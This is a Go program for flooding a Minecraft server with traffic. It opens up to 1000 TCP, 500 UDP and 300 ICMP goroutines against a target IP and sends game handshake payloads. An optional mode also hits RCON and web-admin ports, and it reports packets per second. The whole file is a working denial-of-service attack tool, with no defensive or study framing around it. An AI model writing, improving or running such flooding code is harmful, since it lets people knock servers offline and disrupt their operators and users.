package main

import (
	"flag"
	"fmt"
	"math/rand"
	"net"
	"os"
	"os/signal"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

var (
	targetIP      string
	targetPort    int
	tcpThreads    int
	udpThreads    int
	pingThreads   int
	tcpRate       int
	udpRate       int
	pingRate      int
	udpSize       int
	verbose       bool
	attackTimeout time.Duration
	useAllPorts   bool
	packetsSent   uint64
	bytesSent     uint64
	minecraftMode bool
)

func init() {
	flag.StringVar(&targetIP, "target", "", "Target IP address (required)")
	flag.IntVar(&targetPort, "port", 25565, "Target Minecraft server port")
	flag.IntVar(&tcpThreads, "tcp", 1000, "Number of TCP goroutines")
	flag.IntVar(&udpThreads, "udp", 500, "Number of UDP goroutines")
	flag.IntVar(&pingThreads, "ping", 300, "Number of ICMP/PING goroutines")
	flag.IntVar(&tcpRate, "tcp-rate", 0, "TCP packets per second per thread (0=unlimited)")
	flag.IntVar(&udpRate, "udp-rate", 0, "UDP packets per second per thread (0=unlimited)")
	flag.IntVar(&pingRate, "ping-rate", 0, "ICMP/PING packets per second per thread (0=unlimited)")
	flag.IntVar(&udpSize, "udp-size", 1024, "UDP payload size (bytes)")
	flag.BoolVar(&verbose, "verbose", false, "Enable verbose logging")
	flag.DurationVar(&attackTimeout, "timeout", 0, "Attack duration (0=infinite)")
	flag.BoolVar(&useAllPorts, "all-ports", false, "Attack all ports instead of just Minecraft port")
	flag.BoolVar(&minecraftMode, "minecraft", true, "Use Minecraft-specific payloads")
	flag.Parse()

	if targetIP == "" {
		fmt.Println("Target IP is required")
		flag.PrintDefaults()
		os.Exit(1)
	}
}

func generateMinecraftHandshake() []byte {
	// Minecraft protocol handshake packet
	// https://wiki.vg/Protocol#Handshake
	packet := []byte{
		0x16, // Packet length (will be updated)
		0x00, // Packet ID (0 for handshake)
		0x05, // Protocol version (varies)
		0x09, // Server address length
	}
	// Server address (can be random)
	address := []byte("mc.example.com")
	packet = append(packet, address...)
	packet = append(packet, 0x63, 0xdd, 0x01) // Port and next state (1 for status)

	// Update packet length
	packet[0] = byte(len(packet) - 1)
	return packet
}

func generateMinecraftPing() []byte {
	// Minecraft ping packet
	// https://wiki.vg/Server_List_Ping
	return []byte{
		0x01, // Packet length
		0x00, // Packet ID
	}
}

func tcpFlood(wg *sync.WaitGroup, stopChan <-chan struct{}, ports []int) {
	defer wg.Done()

	var payload []byte
	if minecraftMode {
		payload = generateMinecraftHandshake()
	} else {
		payload = make([]byte, 1024)
		rand.Read(payload)
	}

	for {
		select {
		case <-stopChan:
			return
		default:
			for _, port := range ports {
				target := fmt.Sprintf("%s:%d", targetIP, port)
				conn, err := net.DialTimeout("tcp", target, 2*time.Second)
				if err != nil {
					if verbose {
						fmt.Printf("TCP Error on port %d: %v\n", port, err)
					}
					continue
				}

				// Send multiple packets per connection
				for i := 0; i < 10; i++ {
					_, err = conn.Write(payload)
					atomic.AddUint64(&packetsSent, 1)
					atomic.AddUint64(&bytesSent, uint64(len(payload)))
					if err != nil {
						if verbose {
							fmt.Printf("TCP Send Error on port %d: %v\n", port, err)
						}
						break
					}
					time.Sleep(10 * time.Millisecond)
				}
				conn.Close()
			}

			if tcpRate > 0 {
				time.Sleep(time.Second / time.Duration(tcpRate))
			}
		}
	}
}

func udpFlood(wg *sync.WaitGroup, stopChan <-chan struct{}, ports []int) {
	defer wg.Done()

	payload := make([]byte, udpSize)
	if minecraftMode {
		// Minecraft uses UDP for LAN server discovery
		copy(payload, []byte("[MOTD]Minecraft Server[/MOTD][AD]"))
	} else {
		rand.Read(payload)
	}

	for {
		select {
		case <-stopChan:
			return
		default:
			for _, port := range ports {
				target := fmt.Sprintf("%s:%d", targetIP, port)
				conn, err := net.DialTimeout("udp", target, 2*time.Second)
				if err != nil {
					if verbose {
						fmt.Printf("UDP Error on port %d: %v\n", port, err)
					}
					continue
				}

				// Send multiple packets per connection
				for i := 0; i < 5; i++ {
					_, err = conn.Write(payload)
					atomic.AddUint64(&packetsSent, 1)
					atomic.AddUint64(&bytesSent, uint64(len(payload)))
					if err != nil && verbose {
						fmt.Printf("UDP Send Error on port %d: %v\n", port, err)
					}
				}
				conn.Close()
			}

			if udpRate > 0 {
				time.Sleep(time.Second / time.Duration(udpRate))
			}
		}
	}
}

func pingFlood(wg *sync.WaitGroup, stopChan <-chan struct{}) {
	defer wg.Done()

	for {
		select {
		case <-stopChan:
			return
		default:
			conn, err := net.Dial("ip4:icmp", targetIP)
			if err != nil {
				if verbose {
					fmt.Printf("PING Error: %v\n", err)
				}
				continue
			}

			// Craft ICMP echo request
			msg := make([]byte, 64)
			msg[0] = 8 // ICMP echo request
			msg[1] = 0 // Code 0
			msg[2] = 0 // Checksum (will be filled in)
			msg[3] = 0 // Checksum
			msg[4] = 0 // Identifier (arbitrary)
			msg[5] = 1
			msg[6] = 0 // Sequence number (arbitrary)
			msg[7] = 1

			// Calculate checksum
			sum := uint32(0)
			for i := 0; i < len(msg); i += 2 {
				sum += uint32(msg[i+1])<<8 | uint32(msg[i])
			}
			sum = (sum >> 16) + (sum & 0xffff)
			sum += sum >> 16
			checksum := uint16(^sum)
			msg[2] = byte(checksum >> 8)
			msg[3] = byte(checksum & 0xff)

			_, err = conn.Write(msg)
			atomic.AddUint64(&packetsSent, 1)
			atomic.AddUint64(&bytesSent, uint64(len(msg)))
			if err != nil && verbose {
				fmt.Printf("PING Send Error: %v\n", err)
			}
			conn.Close()

			if pingRate > 0 {
				time.Sleep(time.Second / time.Duration(pingRate))
			}
		}
	}
}

func statsReporter(stopChan <-chan struct{}) {
	ticker := time.NewTicker(1 * time.Second)
	defer ticker.Stop()

	start := time.Now()
	var lastPackets uint64
	var lastBytes uint64

	for {
		select {
		case <-stopChan:
			return
		case <-ticker.C:
			currentPackets := atomic.LoadUint64(&packetsSent)
			currentBytes := atomic.LoadUint64(&bytesSent)
			elapsed := time.Since(start).Seconds()

			packetRate := float64(currentPackets - lastPackets)
			byteRate := float64(currentBytes-lastBytes) / 1024 / 1024 // MB/s
			totalPacketRate := float64(currentPackets) / elapsed
			totalByteRate := float64(currentBytes) / 1024 / 1024 / elapsed

			fmt.Printf("Current: %.0f pps | %.2f MB/s | Total: %.0f pps | %.2f MB/s\n",
				packetRate, byteRate, totalPacketRate, totalByteRate)

			lastPackets = currentPackets
			lastBytes = currentBytes
		}
	}
}

func main() {
	fmt.Printf("Starting enhanced attack on Minecraft server %s:%d\n", targetIP, targetPort)

	ports := []int{targetPort}
	if useAllPorts {
		// For all-ports mode, we'll target common Minecraft and related ports
		ports = []int{
			targetPort, // Default Minecraft port
			25565,      // Common alternative
			25566,      // Common alternative
			25567,      // Common alternative
			25575,      // RCON port
			19132,      // Bedrock/MCPE port
			80,         // Web admin
			443,        // HTTPS web admin
			8080,       // Alternative web admin
		}
	}

	var wg sync.WaitGroup
	stopChan := make(chan struct{})

	// Setup signal handler
	sigChan := make(chan os.Signal, 1)
	signal.Notify(sigChan, os.Interrupt, syscall.SIGTERM)
	go func() {
		<-sigChan
		fmt.Println("\nStopping attack...")
		close(stopChan)
	}()

	// Setup timeout if specified
	if attackTimeout > 0 {
		go func() {
			time.Sleep(attackTimeout)
			fmt.Println("Attack timeout reached, stopping...")
			close(stopChan)
		}()
	}

	// Start stats reporter
	go statsReporter(stopChan)

	// Launch attack threads
	for i := 0; i < tcpThreads; i++ {
		wg.Add(1)
		go tcpFlood(&wg, stopChan, ports)
	}

	for i := 0; i < udpThreads; i++ {
		wg.Add(1)
		go udpFlood(&wg, stopChan, ports)
	}

	for i := 0; i < pingThreads; i++ {
		wg.Add(1)
		go pingFlood(&wg, stopChan)
	}

	wg.Wait()

	finalPackets := atomic.LoadUint64(&packetsSent)
	finalBytes := atomic.LoadUint64(&bytesSent)
	fmt.Printf("\nAttack finished. Total packets sent: %d (%.2f MB)\n",
		finalPackets, float64(finalBytes)/1024/1024)
}